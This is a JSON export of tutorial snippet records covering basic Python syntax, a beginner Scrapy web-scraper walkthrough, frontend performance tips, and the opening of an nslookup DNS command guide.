  },
  {
    "_id": {
      "$oid": "673af836d9565b3898e3033d"
    },
    "type": "code",
    "asc_index": 34,
    "title": "5. Exception Handling",
    "value": "try:\n    x = 10 / 0\nexcept ZeroDivisionError:\n    print(\"Cannot divide by zero!\")",
    "before_description": "5.1. Try, Except\n\nBasic exception handling:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:17:58.331Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:17:58.331Z"
    }
  },
  {
    "_id": {
      "$oid": "673af83fd9565b3898e3033e"
    },
    "type": "code",
    "asc_index": 35,
    "title": "",
    "value": "try:\n    x = int(\"abc\")\nexcept ValueError:\n    print(\"Invalid input!\")\nexcept ZeroDivisionError:\n    print(\"Cannot divide by zero!\")",
    "before_description": "Handling multiple exceptions:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:07.698Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:07.698Z"
    }
  },
  {
    "_id": {
      "$oid": "673af84dd9565b3898e3033f"
    },
    "type": "code",
    "asc_index": 36,
    "title": "",
    "value": "try:\n    file = open(\"myfile.txt\", \"r\")\nexcept FileNotFoundError:\n    print(\"File not found!\")\nfinally:\n    print(\"This will always execute.\")",
    "before_description": "Finally – Code that always runs:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:21.017Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:21.017Z"
    }
  },
  {
    "_id": {
      "$oid": "673af859d9565b3898e30340"
    },
    "type": "code",
    "asc_index": 37,
    "title": "6. File I/O",
    "value": "file = open(\"file.txt\", \"r\")  # \"r\" = read mode",
    "before_description": "6.1. Open, Read, and Write Files\n\nOpen a file:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:33.117Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:33.117Z"
    }
  },
  {
    "_id": {
      "$oid": "673af861d9565b3898e30341"
    },
    "type": "code",
    "asc_index": 38,
    "title": "",
    "value": "content = file.read()  # Read entire file\nprint(content)\nfile.close()  # Always close the file when done",
    "before_description": "Read contents:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:41.808Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:41.808Z"
    }
  },
  {
    "_id": {
      "$oid": "673af869d9565b3898e30342"
    },
    "type": "code",
    "asc_index": 39,
    "title": "",
    "value": "with open(\"file.txt\", \"w\") as file:  # \"w\" = write mode\n    file.write(\"Hello, world!\")",
    "before_description": "Write to a file:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:49.808Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:49.808Z"
    }
  },
  {
    "_id": {
      "$oid": "673af872d9565b3898e30343"
    },
    "type": "code",
    "asc_index": 40,
    "title": "",
    "value": "with open(\"file.txt\", \"r\") as file:\n    for line in file:\n        print(line.strip())  # Strip newline characters",
    "before_description": "Reading lines from a file:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:18:58.054Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:18:58.054Z"
    }
  },
  {
    "_id": {
      "$oid": "673af888d9565b3898e30344"
    },
    "type": "code",
    "asc_index": 41,
    "title": "7. Classes and Objects",
    "value": "class Dog:\n    def __init__(self, name, breed):\n        self.name = name\n        self.breed = breed\n\n    def bark(self):\n        print(self.name + \" says Woof!\")",
    "before_description": "7.1. Define a Class\n\nCreating a class:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:19:20.142Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:19:20.142Z"
    }
  },
  {
    "_id": {
      "$oid": "673af890d9565b3898e30345"
    },
    "type": "code",
    "asc_index": 42,
    "title": "",
    "value": "myDog = Dog(\"Rex\", \"German Shepherd\")\nmyDog.bark()  # Output: Rex says Woof!",
    "before_description": "Create an object:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:19:28.297Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:19:28.297Z"
    }
  },
  {
    "_id": {
      "$oid": "673af89cd9565b3898e30346"
    },
    "type": "code",
    "asc_index": 43,
    "title": "",
    "value": "    class Animal:\n        def speak(self):\n            print(\"Animal speaks\")\n\n    class Dog(Animal):\n        def speak(self):\n            print(\"Dog barks\")\n\n    dog = Dog()\n    dog.speak()  # Output: Dog barks\n\n8. Useful Built-in Functions\n8.1. len()\n\n    Get length of a list, string, etc.:\n\n    myList = [1, 2, 3]\n    print(len(myList))  # Output: 3\n\n8.2. range()\n\n    Generate a range of numbers:\n\n    for i in range(5):  # Loop from 0 to 4\n        print(i)\n\n8.3. sorted()\n\n    Sort a list:\n\n    myList = [3, 1, 4, 1, 5, 9]\n    print(sorted(myList))  # Output: [1, 1, 3, 4, 5, 9]\n",
    "before_description": "7.2. Inheritance\n\nInheritance in classes:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:19:40.713Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:19:40.713Z"
    }
  },
  {
    "_id": {
      "$oid": "673af8add9565b3898e30347"
    },
    "type": "code",
    "asc_index": 44,
    "title": "8. Useful Built-in Functions",
    "value": "myList = [1, 2, 3]\nprint(len(myList))  # Output: 3",
    "before_description": "8.1. len()\n\nGet length of a list, string, etc.:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:19:57.482Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:19:57.482Z"
    }
  },
  {
    "_id": {
      "$oid": "673af8bcd9565b3898e30348"
    },
    "type": "code",
    "asc_index": 45,
    "title": "",
    "value": "for i in range(5):  # Loop from 0 to 4\n    print(i)",
    "before_description": "8.2. range()\n\nGenerate a range of numbers:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:20:12.618Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:20:12.618Z"
    }
  },
  {
    "_id": {
      "$oid": "673af8cad9565b3898e30349"
    },
    "type": "code",
    "asc_index": 46,
    "title": "",
    "value": "myList = [3, 1, 4, 1, 5, 9]\nprint(sorted(myList))  # Output: [1, 1, 3, 4, 5, 9]",
    "before_description": "8.3. sorted()\n\nSort a list:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:20:26.753Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:20:26.753Z"
    }
  },
  {
    "_id": {
      "$oid": "673af8dcd9565b3898e3034a"
    },
    "type": "code",
    "asc_index": 47,
    "title": "",
    "value": "numbers = [1, 2, 3, 4]\nprint(sum(numbers))  # Output: 10",
    "before_description": "8.4. sum()\n\nGet the sum of a list:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:20:44.404Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:20:44.404Z"
    }
  },
  {
    "_id": {
      "$oid": "673af8e7d9565b3898e3034b"
    },
    "type": "code",
    "asc_index": 48,
    "title": "",
    "value": "numbers = [3, 1, 4, 1, 5, 9]\nprint(min(numbers))  # Output: 1\nprint(max(numbers))  # Output: 9",
    "before_description": "8.5. min() and max()\n\nFind minimum and maximum values:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:20:55.666Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:20:55.666Z"
    }
  },
  {
    "_id": {
      "$oid": "673af911d9565b3898e3034c"
    },
    "type": "text",
    "asc_index": 49,
    "title": "",
    "value": "This cheat sheet provides the essential Python concepts, syntax, and functions to help you write clean, efficient Python code.",
    "before_description": "",
    "after_description": "Happy Codding ;)",
    "createdAt": {
      "$date": "2024-11-18T08:21:37.976Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:21:37.976Z"
    }
  },
  {
    "_id": {
      "$oid": "673b422d5f22816a0e6d3b5b"
    },
    "type": "command",
    "asc_index": 0,
    "title": "1. Install Scrapy",
    "value": "pip install scrapy",
    "before_description": "To get started, you need to install Scrapy. You can install it using pip:",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-18T13:33:33.442Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:33:33.442Z"
    }
  },
  {
    "_id": {
      "$oid": "673b423c5f22816a0e6d3b5c"
    },
    "type": "command",
    "asc_index": 1,
    "title": "2. Create a New Scrapy Project",
    "value": "scrapy startproject myscraper",
    "before_description": "After installing Scrapy, create a new project to structure your scraper.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:33:48.985Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:33:48.985Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42485f22816a0e6d3b5d"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "myscraper/\n    scrapy.cfg\n    myscraper/\n        __init__.py\n        items.py\n        middlewares.py\n        pipelines.py\n        settings.py\n        spiders/\n            __init__.py",
    "before_description": "This will create a project folder called myscraper with the following structure:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:34:00.308Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:34:00.308Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42605f22816a0e6d3b5e"
    },
    "type": "code",
    "asc_index": 3,
    "title": "3. Define the Item",
    "value": "import scrapy\n\nclass MyscraperItem(scrapy.Item):\n    title = scrapy.Field()\n    url = scrapy.Field()\n    description = scrapy.Field()",
    "before_description": "In Scrapy, you define the structure of the data you want to scrape in the items.py file. This will represent a structured model for your scraped data.\n\nOpen myscraper/items.py and define an item:",
    "after_description": "Here, we’re defining an item with three fields: title, url, and description.",
    "createdAt": {
      "$date": "2024-11-18T13:34:24.271Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:34:24.271Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42715f22816a0e6d3b5f"
    },
    "type": "command",
    "asc_index": 4,
    "title": "4. Create a Spider",
    "value": "cd myscraper/spiders\ntouch blog_spider.py",
    "before_description": "Now, let's create a spider that will crawl the target website. Spiders are classes that define how a website should be scraped. You can create a spider inside the spiders/ directory.\n\nLet’s create a simple spider for scraping blog posts, for example. Inside the spiders/ directory, create a new file called blog_spider.py.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:34:41.277Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:34:41.277Z"
    }
  },
  {
    "_id": {
      "$oid": "673b427e5f22816a0e6d3b60"
    },
    "type": "code",
    "asc_index": 5,
    "title": "",
    "value": "import scrapy\nfrom myscraper.items import MyscraperItem\n\nclass BlogSpider(scrapy.Spider):\n    name = 'blogspider'\n    start_urls = ['https://example.com/blog']  # Replace with the website you want to scrape\n\n    def parse(self, response):\n        # Extract blog post data\n        for post in response.css('div.post'):\n            item = MyscraperItem()\n            item['title'] = post.css('h2.title a::text').get()\n            item['url'] = post.css('h2.title a::attr(href)').get()\n            item['description'] = post.css('div.description::text').get()\n\n            yield item\n\n        # Follow pagination (if exists)\n        next_page = response.css('a.next::attr(href)').get()\n        if next_page:\n            yield response.follow(next_page, self.parse)",
    "before_description": "Then, open blog_spider.py and add the following code:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:34:54.733Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:34:54.733Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42b35f22816a0e6d3b61"
    },
    "type": "text",
    "asc_index": 6,
    "title": "Explanation:",
    "value": "<ul><li>name: A unique name for the spider.</li>\n<li>start_urls: A list of URLs to begin scraping from.</li>\n<li>parse: The method that is called to process the response from the server. It extracts the data you want and yields it as an Item (defined in items.py).</li>\n<li>response.css(): This is used to extract data using CSS selectors.</li>\n<li>response.follow(): This is used for pagination or following links to scrape multiple pages.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:35:47.193Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:35:47.193Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42c85f22816a0e6d3b62"
    },
    "type": "command",
    "asc_index": 7,
    "title": "5. Run the Spider",
    "value": "scrapy crawl blogspider",
    "before_description": "Now that we have our spider, we can run it and start scraping.\n\nTo run the spider, go back to the root directory of your project (myscraper/) and execute the following command:",
    "after_description": "This will start the spider and begin scraping the data from the start URL (https://example.com/blog in this case).",
    "createdAt": {
      "$date": "2024-11-18T13:36:08.980Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:36:08.980Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42d95f22816a0e6d3b63"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "scrapy crawl blogspider -o output.json",
    "before_description": "If you want to save the scraped data to a file (such as output.json), you can run:",
    "after_description": "This will save the scraped data as a JSON file.",
    "createdAt": {
      "$date": "2024-11-18T13:36:25.665Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:36:25.665Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42ea5f22816a0e6d3b64"
    },
    "type": "code",
    "asc_index": 9,
    "title": "6. Handling Data Pipelines",
    "value": "class MyscraperPipeline:\n    def process_item(self, item, spider):\n        # Process the scraped item, e.g., clean data or save it\n        return item",
    "before_description": "Scrapy has built-in support for processing the data you scrape via pipelines. You can process the scraped data by enabling and configuring pipelines in the pipelines.py file.\n\nHere’s an example of a simple pipeline that saves the scraped data to a database or file.\n\nIn pipelines.py:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:36:42.487Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:36:42.487Z"
    }
  },
  {
    "_id": {
      "$oid": "673b42f45f22816a0e6d3b65"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "ITEM_PIPELINES = {\n   'myscraper.pipelines.MyscraperPipeline': 1,\n}",
    "before_description": "In settings.py, enable your pipeline:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:36:52.874Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:36:52.874Z"
    }
  },
  {
    "_id": {
      "$oid": "673b430e5f22816a0e6d3b66"
    },
    "type": "code",
    "asc_index": 11,
    "title": "7. Handle User-Agent and Throttling (Optional)",
    "value": "# User-Agent to mimic a real browser\nUSER_AGENT = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3'\n\n# Enable auto-throttling to prevent overloading the website\nAUTOTHROTTLE_ENABLED = True\nAUTOTHROTTLE_START_DELAY = 1\nAUTOTHROTTLE_MAX_DELAY = 3\nAUTOTHROTTLE_TARGET_CONCURRENCY = 1.0\n",
    "before_description": "To avoid being blocked by websites, you may need to set a User-Agent and adjust the crawling speed. \nYou can configure these settings in settings.py:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:37:18.670Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:37:18.670Z"
    }
  },
  {
    "_id": {
      "$oid": "673b431d5f22816a0e6d3b67"
    },
    "type": "code",
    "asc_index": 12,
    "title": "8. Handling Errors and Logging",
    "value": "# Enable retry on failed requests\nRETRY_ENABLED = True\nRETRY_TIMES = 3  # Number of retries on failure\n\n# Logging configuration (optional)\nLOG_LEVEL = 'INFO'  # Set to 'DEBUG' for more detailed logs",
    "before_description": "Scrapy automatically handles errors like timeouts and retries. However, you can configure it further in settings.py:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:37:33.791Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:37:33.791Z"
    }
  },
  {
    "_id": {
      "$oid": "673b432c5f22816a0e6d3b68"
    },
    "type": "code",
    "asc_index": 13,
    "title": "9. Advanced Scrapy Features",
    "value": "COOKIES_ENABLED = False  # Disable cookies",
    "before_description": "Handling Cookies\n\nScrapy can handle cookies by default, but if you need to disable or manage cookies, you can adjust the settings:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T13:37:48.340Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:37:48.340Z"
    }
  },
  {
    "_id": {
      "$oid": "673b433b5f22816a0e6d3b69"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "pip install scrapy-splash",
    "before_description": "Scraping Dynamic Content\n\nIf the website loads content dynamically with JavaScript (using frameworks like React, Vue, etc.), Scrapy alone might not be enough. You can use Splash (a headless browser) with Scrapy to render JavaScript content.",
    "after_description": "You can then integrate Scrapy-Splash to handle JavaScript rendering.",
    "createdAt": {
      "$date": "2024-11-18T13:38:03.117Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:38:03.117Z"
    }
  },
  {
    "_id": {
      "$oid": "673b43865f22816a0e6d3b6a"
    },
    "type": "text",
    "asc_index": 15,
    "title": "10. Conclusion",
    "value": "You’ve now created a basic web scraper using Scrapy. Scrapy is a very powerful framework for scraping websites at scale, and its features, such as crawling multiple pages, handling errors, exporting data, and managing requests, make it ideal for large-scale scraping projects.\n\nTo further enhance your scraper, you can:\n<ul><li>Implement XPath selectors instead of CSS selectors.</li>\n<li>Use middlewares to handle advanced functionality like rotating proxies or user agents.</li>\n<li>Set up crawling rules to follow links based on patterns.</li></ul>",
    "before_description": "",
    "after_description": "Scrapy also provides rich documentation and a community of developers if you need help with advanced features or troubleshooting ",
    "createdAt": {
      "$date": "2024-11-18T13:39:18.127Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T13:39:54.684Z"
    }
  },
  {
    "_id": {
      "$oid": "673b671a5f22816a0e6d3b6b"
    },
    "type": "text",
    "asc_index": 0,
    "title": "1. Minimize HTTP Requests",
    "value": "<ul><li>Reduce the number of requests made to the server by combining multiple files, such as CSS, JavaScript, and images, into single files.</li><li>Use image sprites to combine multiple images into one image file and display portions of it as needed using CSS.</li><li>Lazy-load non-essential resources, such as images and iframes, that aren't immediately visible on the page (visible only when the user scrolls to them).</li></ul>",
    "before_description": null,
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-18T16:11:06.675Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:12:40.567Z"
    }
  },
  {
    "_id": {
      "$oid": "673b67e35f22816a0e6d3b6c"
    },
    "type": "text",
    "asc_index": 1,
    "title": "2. Optimize Images",
    "value": "<ul><li>Compress images to reduce their file size without losing quality. Tools like ImageOptim, TinyPNG, or Squoosh can help.</li><li>Use modern image formats like WebP and AVIF, which offer better compression than traditional formats (JPEG, PNG, GIF).</li><li>Responsive images: Use the srcset attribute in <img> tags to serve images based on the user's screen size and resolution.</li><li>Use SVG for vector images where applicable, as SVG files are usually smaller and scale well for different screen sizes.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:14:27.607Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:14:27.607Z"
    }
  },
  {
    "_id": {
      "$oid": "673b68265f22816a0e6d3b6d"
    },
    "type": "text",
    "asc_index": 2,
    "title": "3. Minify and Bundle CSS and JavaScript",
    "value": "<ul><li>Minify CSS, JavaScript, and HTML files to remove unnecessary spaces, comments, and line breaks. Tools like Terser, UglifyJS, and CSSNano are commonly used.</li><li>Bundle multiple CSS and JavaScript files into a single file to reduce the number of HTTP requests.</li><li>Code splitting: Split large JavaScript bundles into smaller chunks, so that only the necessary code for the current page is loaded (using tools like Webpack or Parcel).</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:15:34.406Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:15:34.406Z"
    }
  },
  {
    "_id": {
      "$oid": "673b686d5f22816a0e6d3b6e"
    },
    "type": "code",
    "asc_index": 3,
    "title": "4. Load JavaScript Asynchronously or Defer It",
    "value": "<script src=\"app.js\" async></script>\n<script src=\"app.js\" defer></script>",
    "before_description": "<ul><li>Async: Use the async attribute in &lt;script&gt; tags to load JavaScript files asynchronously, allowing the HTML page to load without waiting for the scripts to finish.</li>\n<li>Defer: Use the defer attribute to delay the execution of the JavaScript file until after the HTML is parsed.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:16:45.726Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:17:38.677Z"
    }
  },
  {
    "_id": {
      "$oid": "673b68fa5f22816a0e6d3b6f"
    },
    "type": "text",
    "asc_index": 4,
    "title": "5. Caching and Browser Storage",
    "value": "<ul><li>Leverage browser caching by setting appropriate cache headers (e.g., Cache-Control and ETag) so that users don't need to re-download assets on every visit.</li><li>Service Workers: Use service workers for advanced caching strategies, like offline support, caching API responses, and background sync.</li><li>LocalStorage and SessionStorage: Use browser storage for saving small amounts of data, reducing the need for server requests. Be mindful of security concerns when using local storage.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:19:06.608Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:19:06.608Z"
    }
  },
  {
    "_id": {
      "$oid": "673b69345f22816a0e6d3b70"
    },
    "type": "text",
    "asc_index": 5,
    "title": "6. Optimize Critical Rendering Path",
    "value": "<ul><li>Prioritize critical CSS: Load only the CSS that is needed to render the above-the-fold content initially. Tools like Critical can help extract and inline critical CSS.</li><li>Lazy-load non-critical CSS: Defer loading of CSS for elements that are not immediately visible.</li><li>Font loading: Use font-display: swap to ensure text is visible while custom fonts are loading. Avoid blocking the rendering process with font requests.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:20:04.948Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:20:04.948Z"
    }
  },
  {
    "_id": {
      "$oid": "673b69a75f22816a0e6d3b71"
    },
    "type": "text",
    "asc_index": 6,
    "title": "7. Reduce and Optimize Third-Party Scripts",
    "value": "<ul><li>Audit third-party libraries: Remove unnecessary third-party scripts (e.g., social media widgets, analytics scripts) that might slow down page load times.</li><li>Asynchronously load third-party scripts: Many third-party scripts can be loaded asynchronously to prevent them from blocking the rest of the page from rendering.</li><li>Lazy-load third-party assets: Load only essential third-party scripts when needed, such as on interaction (e.g., for modals or pop-ups).</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:21:59.112Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:21:59.112Z"
    }
  },
  {
    "_id": {
      "$oid": "673b69cf5f22816a0e6d3b72"
    },
    "type": "text",
    "asc_index": 7,
    "title": "8. Use Content Delivery Networks (CDNs)",
    "value": "<ul><li>Distribute static assets (images, scripts, stylesheets, fonts, etc.) across multiple global servers using a CDN to reduce the distance between the user and the server, improving load times.</li><li>Popular CDNs include Cloudflare, AWS CloudFront, Fastly, and KeyCDN.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:22:39.201Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:22:39.201Z"
    }
  },
  {
    "_id": {
      "$oid": "673b69fc5f22816a0e6d3b73"
    },
    "type": "text",
    "asc_index": 8,
    "title": "9. Optimize Fonts",
    "value": "<ul><li>Limit the number of web fonts used on the page to minimize their impact on load times.</li><li>Use font-display: swap to ensure text is rendered immediately with fallback fonts while the web font is loading.</li><li>Preload fonts using <link rel=\"preload\" href=\"font-url\" as=\"font\" type=\"font/woff2\" crossorigin=\"anonymous\"> to speed up font loading.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:23:24.605Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:23:24.605Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6a245f22816a0e6d3b74"
    },
    "type": "text",
    "asc_index": 9,
    "title": "10. Minimize Render-Blocking Resources",
    "value": "<ul><li>Critical CSS: Inline critical CSS that’s necessary to render the above-the-fold content and defer non-critical CSS.</li><li>JavaScript: Defer or load JavaScript asynchronously to prevent it from blocking rendering.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:24:04.410Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:24:04.410Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6a545f22816a0e6d3b75"
    },
    "type": "code",
    "asc_index": 10,
    "title": "11. Implement Lazy-Loading",
    "value": "<img src=\"image.jpg\" loading=\"lazy\" alt=\"Lazy loaded image\">",
    "before_description": "<ul><li>Images: Use the loading=\"lazy\" attribute for images and iframes, so they only load when they are about to enter the viewport.</li></ul>",
    "after_description": "<ul><li>Videos: Implement lazy loading for videos to ensure they don’t download until the user interacts with them.</li></ul>",
    "createdAt": {
      "$date": "2024-11-18T16:24:52.162Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:25:26.264Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6acb5f22816a0e6d3b76"
    },
    "type": "text",
    "asc_index": 11,
    "title": "12. Enable GZIP/Brotli Compression",
    "value": "<ul><li>GZIP and Brotli compression algorithms can significantly reduce the size of your assets (HTML, CSS, JavaScript) before they are sent over the network.</li><li>Most modern browsers support Brotli, which offers better compression than GZIP, but GZIP is still widely used.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:26:51.064Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:26:51.064Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6ada5f22816a0e6d3b77"
    },
    "type": "text",
    "asc_index": 12,
    "title": "13. Avoid Inline Styles and Scripts",
    "value": "Externalize CSS and JavaScript: Inline styles and scripts block the rendering process. It’s best practice to use external stylesheets and scripts that the browser can cache and load independently.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:27:06.619Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:27:06.619Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6b035f22816a0e6d3b78"
    },
    "type": "text",
    "asc_index": 13,
    "title": "14. Optimize for Mobile Performance",
    "value": "<ul><li>Responsive design: Use media queries and flexible layouts to ensure the site performs well on all screen sizes.</li><li>Touch events: Ensure that touch events and interactions (like scrolling and clicks) are optimized for mobile devices.</li><li>Minimize JavaScript execution: On mobile, heavy JavaScript can cause performance issues, so reduce the amount of JavaScript executed on mobile devices.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:27:47.181Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:30:24.309Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6b365f22816a0e6d3b79"
    },
    "type": "text",
    "asc_index": 14,
    "title": "15. Monitor and Measure Performance",
    "value": "<ul><li>Web Vitals: Track metrics like First Contentful Paint (FCP), Largest Contentful Paint (LCP), Time to Interactive (TTI), First Input Delay (FID), and Cumulative Layout Shift (CLS) to measure performance.</li><li>Lighthouse: Use Google Lighthouse to analyze and identify performance bottlenecks in your web pages.</li><li>Chrome DevTools: Use built-in browser tools to identify render-blocking resources, inefficient scripts, and other performance issues.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:28:38.809Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:28:38.809Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6b705f22816a0e6d3b7a"
    },
    "type": "text",
    "asc_index": 15,
    "title": "Tools and Resources for Performance Optimization:",
    "value": "<ul><li>Google PageSpeed Insights: Provides an in-depth analysis of your site’s performance and suggestions for improvement.</li><li>Lighthouse: Built into Chrome DevTools, Lighthouse provides detailed performance audits.</li><li>WebPageTest: Offers a detailed analysis of a page's load performance from different locations.</li><li>GTmetrix: Provides performance scores and recommendations for improvements.</li><li>PWA (Progressive Web App): For enhanced performance and offline capability.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T16:29:36.955Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:29:36.955Z"
    }
  },
  {
    "_id": {
      "$oid": "673b6b885f22816a0e6d3b7b"
    },
    "type": "text",
    "asc_index": 16,
    "title": "Conclusion",
    "value": "Frontend performance optimization involves a combination of techniques aimed at reducing load times, improving interactivity, and ensuring a smooth experience across different devices and networks. By following the best practices outlined here, you can significantly enhance the speed, responsiveness, and overall user experience of your web applications.",
    "before_description": "",
    "after_description": "Happy Codding ;)",
    "createdAt": {
      "$date": "2024-11-18T16:30:00.174Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T16:30:00.174Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a115f22816a0e6d3b7c"
    },
    "type": "command",
    "asc_index": 0,
    "title": "1. nslookup (Name Server Lookup)",
    "value": "nslookup example.com",
    "before_description": "nslookup is a command-line tool for querying DNS to obtain domain name or IP address mapping.\nBasic Usage\n\n    Query DNS for a domain:",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-19T08:19:29.821Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:19:29.821Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a2a5f22816a0e6d3b7d"
    },
    "type": "command",
    "asc_index": 1,
    "title": "",
    "value": "nslookup -type=A example.com  # Get A (Address) record\nnslookup -type=MX example.com  # Get MX (Mail Exchange) records\nnslookup -type=TXT example.com # Get TXT records",
    "before_description": "* Query specific DNS record type (e.g., A, MX, TXT):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:19:54.608Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:19:54.608Z"
    }
  },
  {
    "_id": {
      "$oid": "673c4a355f22816a0e6d3b7e"
    },
    "type": "command",
    "asc_index": 2,
    "title": "",
    "value": "nslookup example.com 8.8.8.8  # Use Google's public DNS server (8.8.8.8)",
    "before_description": "* Set DNS server for query:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-19T08:20:05.242Z"
    },
    "updatedAt": {
      "$date": "2024-11-19T08:20:05.242Z"
    }
  },
  {
